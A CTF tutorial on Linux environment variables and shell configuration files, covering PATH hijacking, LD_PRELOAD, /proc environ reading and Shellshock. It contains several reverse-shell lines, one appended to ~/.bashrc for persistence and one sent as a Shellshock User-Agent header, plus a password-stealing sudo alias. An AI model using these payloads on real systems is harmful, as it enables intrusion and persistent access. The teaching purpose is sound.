## Linux Fundamentals for CTF — Environment Variables and Shell Configuration

### The Underlying Concept

Environment variables are key-value pairs maintained by the operating system kernel and inherited by processes through the `fork()`/`exec()` system call chain. When a process spawns a child, the child receives a copy of the parent's environment. This inheritance model is foundational to how shells, interpreters, and programs discover runtime configuration without hardcoded paths.

At the kernel level, the environment is stored as a null-terminated array of strings in the process's address space, accessible via the third argument to `main()`:

```c
int main(int argc, char *argv[], char *envp[]) {
    // envp[] is a null-terminated array of "KEY=VALUE" strings
}
```

The C standard library exposes this through `getenv()`, `setenv()`, and `putenv()`. The dynamic linker, shell interpreters, and virtually every userspace program rely on this mechanism.

### How the Shell Reads Configuration

Shells distinguish between **interactive** and **non-interactive** sessions, and between **login** and **non-login** shells. This determines which configuration files are sourced, which is critical when a CTF challenge drops you into a restricted shell or a jail.

**Bash sourcing order:**

|Shell type|Files sourced (in order)|
|---|---|
|Login, interactive|`/etc/profile` → `~/.bash_profile` → `~/.bash_login` → `~/.profile`|
|Non-login, interactive|`/etc/bash.bashrc` → `~/.bashrc`|
|Non-interactive|Only `$BASH_ENV` if set|
|`sh` login|`/etc/profile` → `~/.profile`|

**Zsh sourcing order:**

|Shell type|Files sourced|
|---|---|
|All|`/etc/zsh/zshenv` → `~/.zshenv`|
|Login|`+ /etc/zsh/zprofile` → `~/.zprofile`|
|Interactive|`+ /etc/zsh/zshrc` → `~/.zshrc`|
|Login (post-interactive)|`+ /etc/zsh/zlogin` → `~/.zlogin`|

Understanding this order matters when you have write access to one of these files but not others — or when a challenge restricts which files are loaded.

### Viewing and Manipulating Environment Variables

```bash
env                  # Print all environment variables for the current shell
printenv             # Same, POSIX-compliant alternative
printenv PATH        # Print a single variable
echo $HOME           # Shell expansion of a variable
set                  # Print shell variables AND environment variables (bash built-in)
```

**Setting variables:**

```bash
VAR=value            # Shell variable only — NOT exported to child processes
export VAR=value     # Exported — child processes inherit this
export VAR           # Export a previously set shell variable
declare -x VAR=value # Bash equivalent of export
```

**Unsetting variables:**

```bash
unset VAR            # Remove from shell and environment
```

**Temporary scoping — set for one command only:**

```bash
VAR=value command    # VAR exists only in command's environment, not the parent shell
```

**Example:**

```bash
SECRET=flag{test} python3 -c "import os; print(os.environ['SECRET'])"
```

This runs Python with `SECRET` injected into its environment without permanently exporting it to the shell session.

### Critical Variables for CTF Work

These are the variables you'll encounter, exploit, or manipulate most often.

**`PATH`**

The shell's search path for executables. The shell walks each colon-separated directory left to right and executes the first match.

```bash
echo $PATH
# /usr/local/sbin:/usr/local/bin:/usr/bin:/bin
```

In CTF, `PATH` manipulation is a core privilege escalation and jail escape technique (covered more under PATH hijacking).

**`LD_PRELOAD` and `LD_LIBRARY_PATH`**

Instruct the dynamic linker (`ld.so`) to load a shared library before all others, or to search additional directories for `.so` files.

```bash
LD_PRELOAD=/tmp/evil.so ./target_binary
```

[Inference] This is disabled on setuid binaries by the kernel as a security measure — the linker drops these variables when it detects `euid != uid`. Behavior may vary by libc version and kernel configuration.

**`IFS` (Internal Field Separator)**

Controls how bash splits words during expansion. Default is space, tab, newline.

```bash
IFS=:
for part in $PATH; do echo "$part"; done  # Splits PATH on colons
```

Manipulation of `IFS` is a classic shell jail escape vector.

**`PS1`, `PS2`, `PS4`**

Prompt strings. `PS4` is the prefix for `set -x` (xtrace) debug output — it defaults to `+` but can execute arbitrary commands if set maliciously:

```bash
PS4='$(id)' bash -x script.sh   # Executes id before each traced line
```

**`BASH_ENV`**

If set, bash sources this file for every non-interactive script invocation. This is an injection vector if you can write to the file it points to.

**`ENV`**

The POSIX equivalent of `BASH_ENV`, used by `sh`.

**`CDPATH`**

Search path for `cd`. Analogous to `PATH` but for directory navigation.

**`HISTFILE`, `HISTSIZE`, `HISTCONTROL`**

Control command history. Forensically relevant — challenge authors sometimes hide flags in `.bash_history` or configure history to record attacker actions.

```bash
cat ~/.bash_history
HISTCONTROL=ignoreboth  # Lines starting with space, or duplicates, are not recorded
```

**`TERM`, `SHELL`, `USER`, `HOME`, `LOGNAME`**

Identity and terminal variables. Useful in social-engineering-flavored CTF challenges or when a program trusts these values insecurely.

### Shell Configuration Files as Attack Surfaces

When you gain write access to a user's home directory or `/etc`, these files become persistence and escalation vectors.

```
~/.bashrc          — Runs on every new interactive non-login bash shell
~/.profile         — Runs on login (sh-compatible)
~/.bash_profile    — Runs on bash login shells
~/.zshenv          — Runs for every zsh invocation including scripts
/etc/environment   — System-wide, parsed by PAM (not a shell script — KEY=VALUE only)
/etc/profile.d/    — Drop-in scripts sourced by /etc/profile
/etc/bash.bashrc   — System-wide bashrc
```

**Example:** If you can write to `~/.bashrc` on a target machine, injecting a reverse shell payload means it executes the next time the user opens a terminal.

```bash
echo 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1' >> ~/.bashrc
```

**Example:** If `/etc/environment` is world-writable (a misconfiguration), you can inject variables that affect all user logins via PAM.

### Inspecting Another Process's Environment

On Linux, every running process exposes its environment through `/proc`:

```bash
cat /proc/<PID>/environ          # Null-separated KEY=VALUE pairs
cat /proc/<PID>/environ | tr '\0' '\n'   # Make readable
```

`tr '\0' '\n'` — replaces null bytes (`\0`) with newlines for readability, since the kernel stores them null-delimited.

**Example — reading your own process environment:**

```bash
cat /proc/self/environ | tr '\0' '\n'
```

**Example — reading another process (requires same UID or root):**

```bash
cat /proc/1337/environ | tr '\0' '\n' | grep -i secret
```

This is a forensic technique in CTF when a challenge runs a privileged process that receives a flag via environment variable.

### Recognizing Environment Variable Challenges in CTF

**What they look like:**

- A binary that reads `getenv("FLAG")` or `getenv("SECRET")` — visible in `strings` output or `ltrace`
- A web application that exposes environment variables through misconfigured debug endpoints (`/env`, `/_debug`, `phpinfo()`, `.env` files served by the web server)
- A jail/sandbox where the flag is stored in an environment variable that the restricted shell can still access
- A source code challenge where the program's behavior changes based on an undocumented environment variable

**Recognition pattern:**

- `strings ./binary | grep -i env` — look for `getenv` calls referencing interesting names
- `ltrace ./binary` — traces library calls including `getenv()` at runtime
- `strace ./binary` — lower level; shows `execve()` calls with environment arrays

### Worked Walkthrough Pattern

**Scenario:** A CTF binary reads an environment variable and prints the flag if a condition is met.

**Step 1 — Static analysis:**

```bash
strings ./chal | grep -i "env\|secret\|flag\|key"
```

Suppose you see `SECRET_KEY` in the output.

**Step 2 — Dynamic confirmation:**

```bash
ltrace ./chal 2>&1 | grep getenv
# getenv("SECRET_KEY") = nil
```

The program calls `getenv("SECRET_KEY")` and gets nothing (nil).

**Step 3 — Provide the variable:**

```bash
SECRET_KEY=anything ./chal
# Hmm, wrong value
```

**Step 4 — Deeper analysis if a specific value is needed:**

```bash
ghidra  # or r2, binary ninja
# Decompile and find the strcmp or condition checking the value
```

[Inference] Most binaries that check environment variables either compare against a hardcoded string or use the value as a decryption key. Behavior depends entirely on the binary.

**Step 5 — Supply the correct value:**

```bash
SECRET_KEY=CTF_secret_2024 ./chal
# flag{env_vars_are_everywhere}
```

### PATH Hijacking Pattern

A program calls a command by name without an absolute path — e.g., calls `system("ls")` or a shell script calls `python` instead of `/usr/bin/python`.

```bash
# Malicious binary placed in /tmp
echo '#!/bin/bash' > /tmp/ls
echo 'cat /flag' >> /tmp/ls
chmod +x /tmp/ls

# Prepend /tmp to PATH
PATH=/tmp:$PATH ./vulnerable_program
```

**Why it works:** The shell resolves `ls` by walking `PATH` left to right. `/tmp/ls` is found before `/usr/bin/ls`.

[Inference] This only works when the target program spawns a shell subprocess (via `system()`, `popen()`, or a shell script). Direct `execve()` calls with absolute paths are not affected. Behavior depends on how the program invokes the command.

### `LD_PRELOAD` Injection Pattern

When a binary calls a standard library function you want to intercept:

```c
// evil.c — intercept getenv()
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>

char *getenv(const char *name) {
    if (strcmp(name, "SECRET_KEY") == 0) {
        printf("[*] getenv called for: %s\n", name);
    }
    return NULL;
}
```

```bash
gcc -shared -fPIC -o evil.so evil.c
LD_PRELOAD=./evil.so ./chal
```

`-shared` — produce a shared object (`.so`) `-fPIC` — position-independent code, required for shared libraries `LD_PRELOAD=./evil.so` — instruct the dynamic linker to load this library first, overriding standard library symbols

[Inference] This technique does not work on setuid/setgid binaries under standard kernel configurations. Actual behavior depends on the libc version, kernel security settings, and binary hardening. Not guaranteed to intercept all calls.

### Inspecting Shell Builtins vs. External Commands

In restricted shells, knowing whether a command is a builtin or external matters:

```bash
type ls          # ls is /usr/bin/ls
type cd          # cd is a shell builtin
type export      # export is a shell builtin
```

Builtins cannot be PATH-hijacked. External commands can. This distinction drives jail escape strategies.

```bash
compgen -b       # List all bash builtins
help             # Same, with descriptions
```

### `.env` Files in Web CTF

Many web frameworks (Laravel, Django, Express with `dotenv`, etc.) store secrets in `.env` files at the application root. These are frequently accidentally exposed.

```
http://target.com/.env
```

Common finds in exposed `.env` files:

```
APP_KEY=base64:...
DB_PASSWORD=supersecret
SECRET_KEY=flag{dotenv_exposure}
AWS_SECRET_ACCESS_KEY=...
```

Tools that automate this check include `ffuf`, `feroxbuster`, and wordlists like `SecLists/Discovery/Web-Content/common.txt` which include `.env` as an entry.

### Aliases and Functions as Vectors

Aliases and shell functions can shadow real commands and persist across sessions if injected into `.bashrc` or `.bash_aliases`.

```bash
alias sudo='echo PASSWORD STOLEN; sudo'   # Intercept sudo calls
```

```bash
# Inspect current aliases
alias
# Inspect functions
declare -f
```

In forensics challenges, check for malicious aliases in shell configuration files as indicators of compromise.

### `export -f` — Exporting Shell Functions

Bash allows exporting functions to child processes via `export -f`. This was the mechanism behind the **Shellshock** vulnerability (CVE-2014-6271):

```bash
env x='() { :;}; echo VULNERABLE' bash -c "echo test"
```

The bash parser, when importing an exported function definition, would continue parsing and executing code after the closing `}`. In CTF, Shellshock appears in challenges involving old CGI scripts or bash-based web handlers.

**Recognition:** The target runs bash as a CGI interpreter, or uses bash to process HTTP headers. The `User-Agent` or `Referer` header is passed to bash as an environment variable.

```
User-Agent: () { :;}; /bin/bash -i >& /dev/tcp/attacker/4444 0>&1
```

[Unverified] Whether a specific target is vulnerable depends on the bash version. Shellshock affects bash versions before 4.3 patch 25. Always verify the target's bash version before assuming exploitability.

### Quick Reference — Useful One-Liners

```bash
# See full env of PID
cat /proc/$PID/environ | tr '\0' '\n'

# Find all suid binaries (potential PATH hijack targets)
find / -perm -4000 -type f 2>/dev/null

# Check if binary uses getenv (static)
nm -D ./binary | grep getenv
objdump -d ./binary | grep -A5 getenv

# Run binary with custom env, clean slate
env -i SECRET=flag ./binary
# env -i — start with empty environment, only what you specify

# Source a file without starting a new shell
source ./file   # or: . ./file

# Print sourcing order for current shell
bash --login -c 'echo $0'
```

`env -i` — clears the entire inherited environment before adding your specified variables. Useful for isolating exactly what a program sees.

### Mermaid — Environment Inheritance Chain

```mermaid
graph TD
    A[Kernel: fork()] --> B[Parent Shell<br/>ENV copy passed]
    B --> C[Child Process<br/>receives ENV copy]
    C --> D{Setuid binary?}
    D -- Yes --> E[Kernel strips<br/>LD_PRELOAD, LD_LIBRARY_PATH]
    D -- No --> F[Full ENV inherited<br/>PATH, LD_PRELOAD, etc. active]
    E --> G[Binary runs with<br/>sanitized environment]
    F --> H[Binary runs with<br/>attacker-controlled environment]
```

---

**Related Topics**

- PATH hijacking and SUID exploitation in depth
- `LD_PRELOAD` hooking for binary analysis and exploitation
- Restricted shell (`rbash`) escape techniques
- Shellshock (CVE-2014-6271) — CGI and bash environment parsing
- `/proc` filesystem — process inspection and forensics
- Shell jail escapes — `IFS`, builtins, and interpreter abuse
- `.env` file discovery in web reconnaissance
- Persistence via shell configuration files in post-exploitation
- `strace` and `ltrace` for dynamic environment analysis
- Docker and container environment variable leakage
